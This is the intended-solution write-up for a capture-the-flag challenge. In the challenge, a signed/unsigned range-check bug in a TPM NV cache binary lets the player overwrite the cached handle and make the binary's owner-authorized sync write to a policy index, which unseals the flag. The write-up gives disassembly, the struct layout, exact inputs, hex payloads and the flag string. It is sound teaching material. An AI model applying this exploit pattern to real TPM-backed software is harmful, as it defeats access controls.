# Let Me In: intended solution

## Summary

The binary keeps a `nv_cache` in memory: a handle, a dirty flag, and 0x100 bytes
of data. The handle says which NV index `sync` will write to, and `sync` writes
with the TPM owner authorization the binary holds. The range check on `write`
adds a **signed** offset to an **unsigned** length, so a negative offset is
accepted and the copy lands on the handle and dirty flag. Point the handle at
`POLICY_NV`, sync, and the TPM's real NV state now satisfies the sealed object's
`PolicyNV` policy.

## Step 0 — the state you start from

```
> 1
 cache    : handle 0x01500010  dirty 0  0x100 bytes
 contents :
  0000  6e7661756c742f70...

> 5
[!] PolicyNV: comparison is false
[!] policy session did not complete

> 6
[!] policy not satisfied: the TPM's POLICY_NV does not hold the required value
[!] no flag for you
```

The sealed object's `authPolicy` is
`64ed03ac54309cc063f706f9b04d36432c1adaacc6a15b05c049c74bcf59d300`, the digest a
session accumulates after `PolicyNV(POLICY_NV, 0, EQ, 0102030405060708)`.
`POLICY_NV` is zeroed, so the comparison fails and the session digest stays
all-zero: it can never match. The index is `ownerwrite|ownerread|authread`, so
you cannot write it yourself, and the binary will not hand you the owner
authorization it loaded from disk.

## Step 1 — find the shape of the cache

`nm nvault` (it ships unstripped) gives the map:

```
0000000000001550 t cache_range_ok
0000000000001a20 t cache_base.constprop.0
00000000000026f0 t menu_write
0000000000002620 t menu_sync
0000000000001db0 t menu_unseal
0000000000002140 t menu_policy_check
```

`cache_range_ok` is 24 bytes and says everything:

```
cmp    $0xffffff00,%edi      ; reject offset < -0x100
jl     ...
add    %esi,%edi             ; offset + length, 32-bit, wraps
cmp    $0x100,%edi           ; reject > 0x100
setbe  %al
```

A lower bound but no sign check: `-8 + 8` is `0`, which passes. The write itself
is done from the start of `data`, so an 8-byte write at `-8` covers the two
words in front of the buffer:

```c
struct nv_cache {
    uint32_t nv_handle;      /* data - 8 */
    uint32_t dirty;          /* data - 4 */
    uint8_t  data[0x100];
};
```

## Step 2 — normal writeback (the control case)

```
> 2
 offset > 0
 length > 8
 hex    > 0102030405060708
[+] staged 8 byte(s) at offset 0

> 3
[+] committed 0x100 bytes to NV 0x01500010

> 4
 index (1=PUBLIC_NV 2=POLICY_NV) > 1
 NV 0x01500010:
  0000  0102030405060708...
```

The write path works; it is simply aimed at the public index. `POLICY_NV` still
reads as zeroes, and `6` still refuses.

## Step 3 — retarget the cache

`nv_handle` and `dirty` are the first 8 bytes at offset `-8`, little endian:

```
20005001   -> 0x01500020   (POLICY_NV)
01000000   -> 1            (dirty)
```

```
> 2
 offset > -8
 length > 8
 hex    > 2000500101000000
[+] staged 8 byte(s) at offset -8

> 1
 cache    : handle 0x01500020  dirty 1  0x100 bytes
```

`status` now reports the new handle. **Nothing has happened to the TPM yet** —
and that is the point of the challenge. Open a new connection and look at the
real index:

```
> 4
 index (1=PUBLIC_NV 2=POLICY_NV) > 2
 NV 0x01500020:
  0000  0000000000000000...
```

A cached handle is not TPM state.

## Step 4 — make the binary do the privileged write

Put the magic into the data buffer, retarget, and sync **on the same
connection**:

```
> 2
 offset > 0
 length > 8
 hex    > 0102030405060708

> 2
 offset > -8
 length > 8
 hex    > 2000500101000000

> 3
[+] committed 0x100 bytes to NV 0x01500020
```

`sync` does not whitelist the handle: it writes 0x100 bytes to whatever
`nv_handle` holds, authorized by the owner password it loaded at startup. Both
indices are exactly 0x100 bytes, which is why the same writeback path fits both.

```
> 4
 index (1=PUBLIC_NV 2=POLICY_NV) > 2
 NV 0x01500020:
  0000  0102030405060708...
```

## Step 5 — let the TPM evaluate the policy

```
> 5
[+] PolicyNV(POLICY_NV[0..8) == 0102030405060708) ok
    session digest 64ed03ac54309cc063f706f9b04d36432c1adaacc6a15b05c049c74bcf59d300

> 6
[+] flag: Alphactf{so_thats_why_windows_loves_tpm_so_much}
```

The session digest now equals the sealed object's `authPolicy`, so
`TPM2_Unseal` releases the flag.

## Why every shortcut fails

| Shortcut | Why it dies |
|---|---|
| Write `POLICY_NV` yourself | owner-write only; you have no owner auth |
| Change the cache, skip `sync` | TPM NV unchanged; `PolicyNV` still false |
| Rely on `PUBLIC_NV` holding the magic | the NV index **Name** is folded into the policy digest, so a different index yields a different digest |
| Unseal with an empty password | non-empty `authPolicy` forces a policy session |
| `tpm2_clear` / re-provision | platform and lockout auths are random and discarded |
| Evict and recreate the object | needs owner auth, and the blob is bound to its parent |
| Look for a dump-flag menu entry | there isn't one; the flag only comes out of `TPM2_Unseal` |

## Author notes

The discoverable surface is deliberately three-layered:

1. `status` reports a *handle* and a *dirty flag* as state — because they are.
2. `write` takes a **signed** offset into a buffer, and rejects with two
   different messages (`length out of range` vs `access out of range`), which
   tells a pwn player there are two checks and one of them is arithmetic.
3. The binary itself: 24 bytes of validator, a struct with two words in front of
   the data, and a `sync` that trusts the handle and reaches for the owner auth.

Menu option `5` exists so the fix can be *watched*: it flips from
`comparison is false` to `ok` only after the sync in step 4. Option `4` exists so
"the cache is not the state" is a two-keystroke observation rather than a claim
in a write-up. Neither option reveals the bug; both make the TPM's role legible.
